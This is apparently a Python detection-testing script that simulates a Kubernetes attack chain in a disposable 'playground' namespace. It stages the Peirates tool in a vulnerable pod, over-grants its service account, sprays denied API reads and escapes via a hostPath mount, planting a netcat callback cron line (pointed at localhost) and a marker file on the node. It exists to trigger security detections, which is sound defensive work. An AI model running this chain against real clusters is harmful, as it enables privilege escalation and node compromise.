#!/usr/bin/env python3
"""Peirates SA pivot — workload pod → over-privileged SA → hostPath pod → host write.

See README.md for the full chain. Run:  python3 detonate.py [-w] [-s] [-n playground] [--dry-run]
"""

import json
import os
import subprocess
import sys
import tarfile
import tempfile
import time
import urllib.request
import uuid
from contextlib import ExitStack, contextmanager
import lzma

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "scripts"))
from k8s_tool import NC, RED, Runner  # noqa: E402

MANIFEST = os.path.join(os.path.dirname(os.path.abspath(__file__)), "manifest.yaml")
TARGET_SELECTOR = "app=langflow-vulnerable"

PEIRATES_VERSION = "v1.1.34"
PEIRATES_URL = ("https://github.com/inguardians/peirates/releases/download/"
                f"{PEIRATES_VERSION}/peirates-linux-amd64.tar.xz")
PEIRATES_IN_POD = "/tmp/peirates"

# Inert netcat callback for the planted cron line (also the cleanup grep key).
CALLBACK_IP = "127.0.0.1"
CALLBACK_PORT = "4444"

MARKER_FILE = "PWNED-BY-PEIRATES"
MARKER_POD = "attack-pod-pwned"


# Read-only endpoints the workload SA (playground:default) cannot touch: the
# temporary grant covers only pods get/list/create/delete and pods/exec create,
# so every path below answers 403 Forbidden. Reading them from inside the pod
# with the pod's own SA token (like an attacker mapping the compromised SA's
# reach) produces one denied audit event per distinct endpoint from one user.
# Past ~10 distinct denied endpoints in the default rule's 5-minute window,
# the default Cloud SIEM rule "A Kubernetes user attempted to perform a high
# number of actions that were denied" fires, and its signal carries
# usr.extra.authentication.kubernetes.io/pod-uid — the pod UID, i.e. the
# cross-product correlation key that bumps this pod's Workload Protection
# signals (offensive_k8s_tool, the lateral movement attack chain).
DENIED_ENDPOINT_GROUPS = {
    "core": ("secrets", "configmaps", "persistentvolumeclaims", "serviceaccounts",
             "services", "endpoints", "limitranges", "resourcequotas",
             "replicationcontrollers"),
    "apps": ("deployments", "daemonsets", "statefulsets", "replicasets"),
    "batch": ("jobs", "cronjobs"),
    "rbac.authorization.k8s.io": ("roles", "rolebindings"),
    "networking.k8s.io": ("ingresses",),
}


def denied_endpoint_paths(namespace):
    paths = [f"/api/v1/namespaces/{namespace}/{res}"
             for res in DENIED_ENDPOINT_GROUPS["core"]]
    for group, resources in DENIED_ENDPOINT_GROUPS.items():
        if group == "core":
            continue
        paths += [f"/apis/{group}/v1/namespaces/{namespace}/{res}" for res in resources]
    # Cluster-scoped reads, and the namespace object itself.
    paths += ["/api/v1/nodes", f"/api/v1/namespaces/{namespace}"]
    return paths


def get_langflow_pod(r):
    pod = r.find_pod(TARGET_SELECTOR)
    if r.dry_run:
        return pod, "<node>", "<image>"
    proc = r.kubectl("get", "pod", pod, "-o", "json", capture=True)
    spec = json.loads(proc.stdout)
    return pod, spec["spec"]["nodeName"], spec["spec"]["containers"][0]["image"]


def fetch_peirates(r):
    """Download and cache the official peirates release binary."""
    cachedir = os.path.join(tempfile.gettempdir(), f"peirates-{PEIRATES_VERSION}")
    binary = os.path.join(cachedir, "peirates-linux-amd64", "peirates")
    if r.dry_run:
        return "<peirates-binary>"
    if not os.path.isfile(binary):
        os.makedirs(cachedir, exist_ok=True)
        tarball = os.path.join(cachedir, "peirates.tar.xz")
        print(f"Downloading {PEIRATES_URL} ...")
        urllib.request.urlretrieve(PEIRATES_URL, tarball)
        with tarfile.open(fileobj=lzma.open(tarball), mode="r|") as tar:
            tar.extractall(cachedir)
    return binary


def stage_binary_in_pod(r, pod, local_binary):
    """Stream the binary into the pod (binary-safe, bypasses r.run)."""
    if not r.silent:
        print(f"```\n$ kubectl -n {r.namespace} exec -i {pod} -- "
              f"sh -c 'cat > {PEIRATES_IN_POD} && chmod +x {PEIRATES_IN_POD}' < {local_binary}\n```\n")
    if r.dry_run:
        return
    with open(local_binary, "rb") as f:
        proc = subprocess.run(
            ["kubectl", "-n", r.namespace, "exec", "-i", pod, "--", "sh", "-c",
             f"cat > {PEIRATES_IN_POD} && chmod +x {PEIRATES_IN_POD}"],
            stdin=f)
    if proc.returncode != 0:
        raise RuntimeError("failed to stage the peirates binary into the pod")


def pod_exec(r, pod, shcmd, capture=True, check=True, input=None):
    cmd = ["kubectl", "-n", r.namespace, "exec"]
    if input is not None:
        cmd.append("-i")
    cmd += [pod, "--", "sh", "-c", shcmd]
    return r.run(cmd, capture=capture, check=check, input=input)


def show(proc, lines=14):
    if proc is None or not proc.stdout:
        return
    print("\n".join(proc.stdout.strip().splitlines()[:lines]), "\n")


def nodes(r):
    if r.dry_run:
        return ["<node>"]
    proc = r.run(["kubectl", "get", "nodes", "-o", "jsonpath={range .items[*]}{.metadata.name}{'\\n'}{end}"],
                 capture=True)
    return [n for n in proc.stdout.splitlines() if n]


def node_internal_ip(r, node):
    if r.dry_run:
        return "<node-ip>"
    proc = r.run(["kubectl", "get", "node", node,
                  "-o", "jsonpath={.status.addresses[?(@.type=='InternalIP')].address}"],
                 capture=True)
    return proc.stdout.strip()


def run_on_node(r, node, shcmd, timeout=180):
    """One-shot kubectl debug command on a node; returns the debug pod's logs."""
    before = {line.strip() for line in (r.kubectl("get", "pods", "-o", "name",
                capture=True, check=False).stdout or "").splitlines()
              if "node-debugger-" in line} if not r.dry_run else set()
    created = r.run(["kubectl", "debug", "-n", r.namespace, f"node/{node}",
                     "--image=busybox:1.36", "--profile=general", "--", "sh", "-c", shcmd],
                    capture=True, check=False)
    if r.dry_run:
        return None
    if created.returncode:
        raise RuntimeError("Debugger creation failed; leaving existing pods untouched")
    # kubectl reports the created name. A new pod in a namespace-wide listing
    # alone is insufficient evidence of ownership, even if only one appeared.
    reported = set()
    for line in (created.stdout + "\n" + created.stderr).splitlines():
        words = line.split()
        if words[:3] == ["Creating", "debugging", "pod"] and len(words) >= 4:
            reported.add("pod/" + words[3])
    if len(reported) != 1:
        raise RuntimeError("Could not confirm which debugger was created; leaving pods untouched")
    deadline = time.time() + timeout
    target = None
    while time.time() < deadline and target is None:
        new = {line.strip() for line in (r.kubectl("get", "pods", "-o", "name",
                   capture=True, check=False).stdout or "").splitlines()
               if "node-debugger-" in line} - before
        if new:
            if new != reported:
                raise RuntimeError("Debugger ownership is ambiguous; leaving pods untouched")
            target = next(iter(new))
        else:
            time.sleep(2)
    if target is None:
        raise RuntimeError(f"could not find the kubectl debug pod created on {node}")
    while time.time() < deadline:
        proc = r.kubectl("get", target, "-o", "jsonpath={.status.phase}",
                         capture=True, check=False)
        if proc.stdout and proc.stdout.strip() not in ("Pending", "Running"):
            break
        time.sleep(3)
    logs = r.kubectl("logs", target, capture=True, check=False).stdout
    r.kubectl("delete", target, check=False)
    return logs


GRANT_NAME = "langflow-sa-pod-creator"


def revoke_if_owned(r, resource, manager, created_uids):
    result = r.kubectl("get", f"{resource}/{GRANT_NAME}", "--ignore-not-found",
                       "--show-managed-fields", "--request-timeout=10s", "-o", "json", capture=True)
    if result is None or not result.stdout.strip():
        return
    metadata = json.loads(result.stdout)["metadata"]
    if resource in created_uids:
        if metadata["uid"] != created_uids[resource]:
            return
    elif not any(field.get("manager") == manager for field in metadata.get("managedFields", [])):
        return
    # The API rejects the delete if someone replaces this object after the GET.
    uri = f"/apis/rbac.authorization.k8s.io/v1/namespaces/{r.namespace}/{resource}/{GRANT_NAME}"
    options = {"apiVersion": "v1", "kind": "DeleteOptions", "preconditions": {"uid": metadata["uid"]}}
    r.kubectl("delete", "--raw", uri, "-f", "-", "--request-timeout=10s",
              input=json.dumps(options), capture=True)


@contextmanager
def temporary_workload_access(r):
    resources = ("roles", "rolebindings")
    existing = r.kubectl("get", *(f"{kind}/{GRANT_NAME}" for kind in resources),
                         "--ignore-not-found", "-o", "name", capture=True)
    if existing is not None and existing.stdout.strip():
        raise RuntimeError(f"Workload RBAC already exists; leaving it untouched: {existing.stdout.strip()}")

    # Create the checked-in Role first. A conflict must stop before the binding.
    with open(MANIFEST, encoding="utf-8") as manifest:
        role, binding = manifest.read().split("\n---\n")
    manager = f"playground-{uuid.uuid4().hex}"
    created_uids = {}
    with ExitStack() as cleanup:
        for resource, document in zip(resources, (role, binding)):
            # Register before the request, in case the server creates the object
            # but the client is interrupted before receiving its UID.
            cleanup.callback(revoke_if_owned, r, resource, manager, created_uids)
            result = r.kubectl("create", "--field-manager", manager, "-f", "-",
                               "-o", "jsonpath={.metadata.uid}", input=document, capture=True)
            if result is not None and result.stdout.strip():
                created_uids[resource] = result.stdout.strip()
        yield


def run_steps(r, pod, node, image):
    r.confirm()

    r.step("Stage the peirates release binary in the compromised pod")
    binary = fetch_peirates(r)
    stage_binary_in_pod(r, pod, binary)
    r.confirm()

    r.step("Recon — peirates list-secrets (denied: no secrets permissions)")
    show(pod_exec(r, pod, f"{PEIRATES_IN_POD} -c -m list-secrets"), lines=4)
    r.confirm()

    r.step("RBAC enumeration spray — denied reads across many distinct endpoints")
    # Fuel for the cross-product correlation: the default Cloud SIEM rule
    # ("A Kubernetes user attempted to perform a high number of actions that
    # were denied") requires >10 DISTINCT denied endpoints per user within 5
    # minutes, and custom rules do not qualify as correlation evidence — only
    # default rules do. The spray runs before the remote-access step so the
    # audit-side pod-UID signal exists by the time the lateral movement legs
    # (peirates exec + outbound SSH) create their runtime signal.
    spray = "\n".join([
        "import ssl, urllib.request, urllib.error",
        'tok = open("/var/run/secrets/kubernetes.io/serviceaccount/token").read().strip()',
        'ctx = ssl.create_default_context(cafile="/var/run/secrets/kubernetes.io/serviceaccount/ca.crt")',
        f"paths = {denied_endpoint_paths(r.namespace)!r}",
        "denied = 0",
        "for p in paths:",
        '    req = urllib.request.Request("https://kubernetes.default.svc" + p,',
        '                                 headers={"Authorization": "Bearer " + tok})',
        "    try:",
        "        urllib.request.urlopen(req, context=ctx, timeout=5)",
        '        print("ALLOWED", p)',
        "    except urllib.error.HTTPError as e:",
        "        print(e.code, p)",
        "        denied += e.code == 403",
        'print(f"{denied}/{len(paths)} endpoints denied")',
    ])
    show(pod_exec(r, pod, "python3 -", input=spray), lines=25)
    r.confirm()

    r.step("Remote access — outbound connect to port 22 on a node")
    # Completes the lateral movement correlation legs. The peirates exec fires
    # offensive_k8s_tool (network reconnaissance) and the connect to a
    # non-loopback IP:22 fires ssh_outbound_connection (remote access). Both
    # run in the SAME kubectl exec session so they share one correlation key —
    # the groupBy the correlation rule joins on (a separate exec would get a
    # different k8s_session_* key and the legs could not group together).
    node_ip = node_internal_ip(r, node)
    pod_exec(r, pod,
             f"{PEIRATES_IN_POD} -c -m list-secrets; "
             f"python3 -c \"import socket; socket.create_connection(('{node_ip}', 22), timeout=3).close()\"")
    r.confirm()

    r.step("Escape — peirates attack-pod-hostpath-mount (host /etc/crontab write)")
    show(pod_exec(r, pod,
                  f"printf '{CALLBACK_IP}\\n{CALLBACK_PORT}\\n' | "
                  f"{PEIRATES_IN_POD} -c -m attack-pod-hostpath-mount"), lines=30)
    r.confirm()

    r.step(f"Host write — second hostPath pod creates /etc/{MARKER_FILE}")
    manifest = f"""apiVersion: v1
kind: Pod
metadata:
  name: {MARKER_POD}
  namespace: {r.namespace}
spec:
  nodeName: {node}
  # Different SA from the creator: the audit create-pods event shows the
  # workload SA (playground:default) building a pod that runs as another
  # identity (playground-sa, an existing unbound SA in the namespace).
  serviceAccountName: playground-sa
  containers:
  - name: attack-container
    image: {image}
    imagePullPolicy: IfNotPresent
    command: ["/bin/sh","-c","echo 'Host filesystem written via peirates hostPath pod' > /root/etc/{MARKER_FILE}; sleep 30"]
    volumeMounts:
    - mountPath: /root
      name: mount-fsroot
  restartPolicy: Never
  volumes:
  - name: mount-fsroot
    hostPath:
      path: /
"""
    pod_exec(r, pod, "cat > /tmp/a2.yaml", input=manifest)
    show(pod_exec(r, pod, f"{PEIRATES_IN_POD} -c -m 'kubectl apply -f /tmp/a2.yaml'"), lines=10)
    r.kubectl("wait", "--for=jsonpath={.status.phase}=Succeeded",
              f"pod/{MARKER_POD}", "--timeout=180s", check=False)
    r.confirm()

    r.step("Verify the host artifacts on every node")
    for n in nodes(r):
        logs = run_on_node(r, n,
                           f"ls /host/etc/crontab /host/etc/{MARKER_FILE} 2>/dev/null; "
                           f"tail -1 /host/etc/crontab 2>/dev/null; echo NODE-DONE")
        if logs is not None:
            print(f"  {n}:\n{logs.strip()}\n")
    r.confirm()


def main():
    r = Runner.from_args(description=__doc__.splitlines()[0])
    if r.namespace != "playground":
        raise RuntimeError("This scenario's RBAC manifest is scoped to the playground namespace.")

    r.banner("Educational Security Simulation — Peirates SA pivot → hostPath escape",
             warning="Use a disposable cluster with disposable worker nodes. "
                     "Cleanup can delete existing node crontabs.")

    pod, node, image = get_langflow_pod(r)
    uid = r.pod_uid(pod)
    r.join_key("compromised langflow pod UID", uid)

    r.step("Over-grant the workload SA (create pods + exec)")
    with temporary_workload_access(r):
        run_steps(r, pod, node, image)

    r.step("Cleanup — remove scenario artifacts")
    for n in nodes(r):
        run_on_node(r, n,
                    f"grep -q {CALLBACK_PORT} /host/etc/crontab 2>/dev/null && "
                    f"rm -f /host/etc/crontab; "
                    f"rm -f /host/etc/{MARKER_FILE}")
    r.kubectl("delete", f"pod/{MARKER_POD}", "--ignore-not-found", check=False)
    pod_exec(r, pod, f"rm -f {PEIRATES_IN_POD} /tmp/a2.yaml", check=False)

    if r.dry_run:
        r.done("Dry run finished.")
    else:
        r.done(f"Cleanup attempted. Marker success and cluster restoration are unverified "
               f"(pod UID {uid}).")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("Interrupted. Temporary workload permissions and host changes may remain "
              "until the disposable cluster and its workers are torn down.", file=sys.stderr)
        sys.exit(130)
    except RuntimeError as e:
        print(f"{RED}ERROR: {e}{NC}", file=sys.stderr)
        sys.exit(1)
